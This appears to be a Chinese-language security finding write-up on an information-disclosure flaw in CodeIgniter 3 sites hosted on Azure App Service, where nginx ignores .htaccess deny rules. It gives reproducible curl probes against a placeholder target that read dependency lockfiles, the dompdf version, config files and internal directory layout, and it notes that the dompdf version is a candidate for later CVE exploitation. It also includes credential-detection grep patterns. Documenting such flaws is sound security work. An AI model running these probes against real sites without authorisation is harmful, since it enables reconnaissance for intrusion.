# CI3 + Azure App Service：/application/**、/vendor/** 非 .php 静态文件零凭据直读

> 根因：站点自身 `.htaccess` 声明全拒（`Require all denied` / `Deny from all`），但 Azure App Service 的 nginx 不执行 .htaccess，故该可读面是**结构性**的，覆盖所有 .htaccess 保护路径。与 Roundcube/WooCommerce 的同类泄露是不同产品、不同根因（库内各有条目）。

## 前置条件
- 无需任何账号/Cookie/Token。
- **必须绕开本地 MitM 代理**：`curl --noproxy '*'` 直连源站（走平台代理会 SSL EOF 造成假阴性）。
- 目标 Azure App Service 的 nginx 未对 .htaccess 的 `Require all denied` 生效。

## 判据（各状态码基线，缺一即误判）
| 现象 | 含义 |
|---|---|
| 404|153 | nginx 404（不存在，基线） |
| 404|16 | CI3「File not found.」 |
| 200|142 | CI3「Directory access is forbidden」目录守卫体（**不算泄露**） |
| 200|31 | 「No direct script access allowed」PHP 存在但有 BASEPATH 守卫 |
| 403|153 | nginx 403（真实目录被 ACL 拒，目录存在性 oracle：403 非 404 = 目录真实存在） |
| 200 + 正文可解析 | 决定性命中：非 .php 文件被直读 |

## 复现步骤

### 1) 基线：排除统一伪造
```
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}|%{size_download}\n' \
  https://<target>/zz_nope_9f3a.json
```
→ 404|153（nginx 404 基线）。

### 2) 目录守卫体（对照，非泄露）
```
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}|%{size_download}\n' \
  https://<target>/application/composer.json
```
→ 200|142（`<p>Directory access is forbidden.</p>`）。

### 3) 决定性命中：依赖树精确版本零凭据可读
```
curl -sk --noproxy '*' https://<target>/application/third_party/composer.lock
```
→ 200|30762，完整 Composer lock：packages 12 条（guzzlehttp/guzzle 7.10.0、pusher/pusher-php-server 7.2.7 等），packages-dev 0 条，content-hash 一并读出。

```
curl -sk --noproxy '*' https://<target>/application/third_party/vendor/composer/installed.json
```
→ 200|31968，`{"packages":[{"name":"guzzlehttp/guzzle","version":"7.10.0",...}]`，install-path 为相对路径。

### 4) 第二套独立 composer 树（此前未记录）
```
curl -sk --noproxy '*' https://<target>/vendor/composer/installed.json
```
→ 200|1930，仅 `{"packages":[{"name":"twilio/sdk","version":"8.8.6",...}],"dev":true}` —— 与 /application/third_party/vendor 内容不同，证明是根级独立部署的第二套依赖树。

### 5) dompdf 精确版本
```
curl -sk --noproxy '*' https://<target>/application/third_party/dompdf/VERSION
```
→ 200|6，正文 `0.8.0`（落在多个高危 CVE 受影响区间，是下一步可利用假设的输入，但需先找到 web 可达的 PDF 生成入口）。

### 6) 根因确认
```
curl -sk --noproxy '*' https://<target>/application/.htaccess
```
→ 200|128，`<IfModule authz_core_module> Require all denied </IfModule><IfModule !authz_core_module> Deny from all </IfModule>` —— 站点自己声明全拒，但在 Azure/nginx 语义下不生效。

另可读 `/web.config`（CI3 Clean URLs 重写规则 + ipSecurity 配置）。

### 7) 目录存在性 oracle（403 非 404 = 真实存在）
/db/、/application/third_party/vendor/、/application/third_party/dompdf/lib/fonts/、/web_assets/uploads/ 等返回 nginx 403|153 而非 404，可确认内部目录结构（/db/ 是此前未记录的真实目录）。

### 8) 同批可读的包元数据（正文均可读）
各包 composer.json / CHANGELOG.md / README.md / LICENSE，以及 dompdf 的 lib/res/html.css、lib/fonts/*.ttf 等。

## 内容敏感度自检
对全部抓取正文 grep 凭据模式（passw/secret/api_key/token/smtp/mysql/dbname/hostname/redis/sk_live/AKIA 等）与绝对路径模式（`C:\`、`/home/<user>`、`/var/www`）——**零命中**；installed.json 的 install-path 全为相对路径。故本条只主张「依赖指纹 + 内部结构暴露」，**不主张凭据泄露**。

## 影响与边界
- 已证实：匿名零凭据获得完整 Composer 依赖清单与精确到 patch 的版本号、两套 composer 树、dompdf 版本、内部目录结构与 web.config。
- 未证实：未找到 web 可达的 PDF 生成入口（dompdf www/ 404、dompdf.php 404），CVE 对版本仅属分析假设，未触发。
- 证伪条件：① composer.lock 若 404/153 或 200|31/142 则本条不成立；② 两套 installed.json 若内容相同则"第二套树"为重复计数（实测不同）；③ 若命中正文含凭据/绝对路径则应升级严重度（实测零命中）。

## 失败常见原因
- **走代理**：平台 MitM 代理会造成 SSL EOF 假阴性，必须 `--noproxy '*'` 直连。
- **把守卫体 200 误判为泄露**：注意 Content-Length 142（目录体）/ 31（PHP 守卫体），与真实文件的 30762/31968 区分。
- **WAF 伪造 200**：用随机不存在路径的 404 基线 + 命中体结构完整性（可解析 JSON）排除。
- **期望凭据泄露**：本类命中正文通常无凭据，别强行升级结论。